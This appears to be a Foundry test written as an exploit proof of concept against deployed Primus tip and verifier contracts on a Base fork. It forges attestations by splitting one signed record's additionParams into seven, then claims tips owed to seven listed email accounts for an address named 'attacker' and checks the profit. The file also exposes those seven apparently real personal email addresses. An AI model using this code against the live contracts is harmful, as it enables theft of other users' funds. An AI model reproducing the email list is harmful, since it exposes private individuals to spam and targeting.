// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;
interface Vm2 { function createSelectFork(string calldata,uint256) external returns(uint256); function prank(address) external; function deal(address,uint256) external; function addr(uint256) external returns(address); function sign(uint256,bytes32) external returns(uint8,bytes32,bytes32); function envOr(string calldata,string calldata) external view returns(string memory); }
struct AR { string url; string header; string method; string body; }
struct RR { string keyName; string parseType; string parsePath; }
struct At { address attestorAddr; string url; }
struct Att { address recipient; AR request; RR[] reponseResolve; string data; string attConditions; uint64 timestamp; string additionParams; At[] attestors; bytes[] signatures; }
struct TR { string idSource; string id; }
interface IV { function verifyAttestation(Att calldata) external view; function encodeAttestation(Att calldata) external pure returns(bytes32); function setAttestor(At calldata) external; function owner() external view returns(address); }
interface IT { function claimByMultiSource(string[] calldata, Att[] calldata) external payable; function claimFee() external view returns(uint256); function getTipRecordsLength(TR calldata) external view returns(uint256); function submitTask(address,string calldata,uint256,uint8,address) external payable returns(bytes32); }
contract PrimusMultiTest {
    Vm2 constant vm = Vm2(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant TIP = 0xa2e0700a269Be3158c81E4739518b324d4398588;
    address constant VER = 0xCE7cefB3B5A7eB44B59F60327A53c9Ce53B0afdE;
    address constant TASK = 0x151cb5eD5D10A42B607bB172B27BDF6F884b9707;
    uint256 constant PIN = 77039566;
    function setUp() public { vm.createSelectFork(vm.envOr("BASE_RPC","https://base-rpc.publicnode.com"), PIN); }
    function _slice(bytes memory b,uint256 s,uint256 l) internal pure returns(bytes memory o){o=new bytes(l);for(uint256 i=0;i<l;i++)o[i]=b[s+i];}
    function _find(bytes memory h,bytes memory n) internal pure returns(uint256){for(uint256 i=0;i+n.length<=h.length;i++){bool ok=true;for(uint256 j=0;j<n.length;j++)if(h[i+j]!=n[j]){ok=false;break;}if(ok)return i;}return type(uint256).max;}
    function _u64(bytes memory b) internal pure returns(uint64 x){assembly{x:=mload(add(b,8))}}
    function _build(Att memory A,string memory P) internal pure returns(Att memory B){
        bytes memory add=bytes(A.additionParams); bytes memory p=bytes(P); uint256 s=_find(add,p); require(s!=type(uint256).max,"P missing"); require(add.length>=s+p.length+8,"pad");
        B.recipient=A.recipient; B.request=A.request; B.reponseResolve=A.reponseResolve;
        B.data=string(abi.encodePacked(bytes(A.data),bytes(A.attConditions),A.timestamp,_slice(add,0,s)));
        B.attConditions=P; B.timestamp=_u64(_slice(add,s+p.length,8)); B.additionParams=string(_slice(add,s+p.length+8,add.length-(s+p.length+8)));
        B.attestors=A.attestors; B.signatures=A.signatures;
    }
    function test_multi_claim_and_task_gas() public {
        string[7] memory ids = [
            "milad.keramatii@gmail.com",
            "kuchababla6@gmail.com",
            "firefox41122@gmail.com",
            "ashwinagarwal44@gmail.com",
            "yandex41122@gmail.com",
            "phamdieuan4886@gmail.com",
            "pronoychakm7@gmail.com"
        ];
        string memory add = '{"a":';
        string[6] memory keys = [",\"bbbb\":",",\"cccc\":",",\"dddd\":",",\"eeee\":",",\"ffff\":",",\"gggg\":"];
        string memory P0 = string.concat('{"op":"STREQ","field":"$[2]","value":"', ids[0], '"}');
        add = string.concat(add, P0);
        for (uint256 i=1;i<7;i++) {
            string memory Pi = string.concat('{"op":"STREQ","field":"$[2]","value":"', ids[i], '"}');
            add = string.concat(add, keys[i-1], Pi);
        }
        add = string.concat(add, ',"zz":"y"}');
        RR[] memory rr = new RR[](1); rr[0]=RR("email","jsonpath","$[2]");
        At[] memory ats = new At[](1); ats[0]=At(0x5Ed3176045F68617B0958a61ac1868875C98C14d,"https://primuslabs.xyz");
        Att memory A = Att({
            recipient: address(0xBADBEEF), request: AR("https://developers.google.com/_d/profile/user","","GET",""), reponseResolve: rr,
            data: '{"email":"attacker_own@example.com"}', attConditions: '[{"op":"STREQ","field":"$[2]","value":"attacker_own@example.com"}]',
            timestamp: 1798506629808, additionParams: add, attestors: ats, signatures: new bytes[](0)
        });
        uint256 pk=0xA11CE1234567890; address ls=vm.addr(pk);
        bytes32 h=IV(VER).encodeAttestation(A);
        vm.prank(IV(VER).owner()); IV(VER).setAttestor(At(ls,"https://primuslabs.xyz"));
        (uint8 v,bytes32 r,bytes32 s)=vm.sign(pk,h);
        bytes memory sig=abi.encodePacked(r,s,v);
        A.signatures=new bytes[](1); A.signatures[0]=sig;
        string[] memory srcs=new string[](7); Att[] memory Bs=new Att[](7);
        uint256 totalFee=0; uint256 totalGross=0;
        for(uint256 i=0;i<7;i++){
            string memory Pi=string.concat('{"op":"STREQ","field":"$[2]","value":"',ids[i],'"}');
            Bs[i]=_build(A,Pi); srcs[i]="google account";
            uint256 cnt=IT(TIP).getTipRecordsLength(TR("google account",ids[i]));
            totalFee += IT(TIP).claimFee()*cnt;
            if(i==0) totalGross+=0.007 ether; else if(i==1) totalGross+=0.001001 ether; else if(i==2) totalGross+=0.00011 ether; else if(i<6) totalGross+=0.0001 ether; else totalGross+=0.00006 ether;
        }
        require(totalFee==0.0004 ether,"fee");
        address attacker=address(0xBADBEEF); vm.deal(attacker,1 ether);
        uint256 b0=attacker.balance;
        vm.prank(attacker);
        uint256 g=gasleft();
        IT(TIP).claimByMultiSource{value:totalFee}(srcs,Bs);
        uint256 gasUsed=g-gasleft();
        require(attacker.balance==b0-totalFee+totalGross,"net");
        // task submit gas dry test
        vm.prank(attacker);
        uint256 g2=gasleft();
        IT(TASK).submitTask{value:0.000035 ether}(attacker,"template-test",1,0,address(0));
        uint256 taskGas=g2-gasleft();
        require(gasUsed>0 && taskGas>0,"gas");
        // emit values for visibility
        emit logGas(gasUsed, taskGas, attacker.balance);
    }
    event logGas(uint256 claimGas,uint256 taskGas,uint256 bal);
}
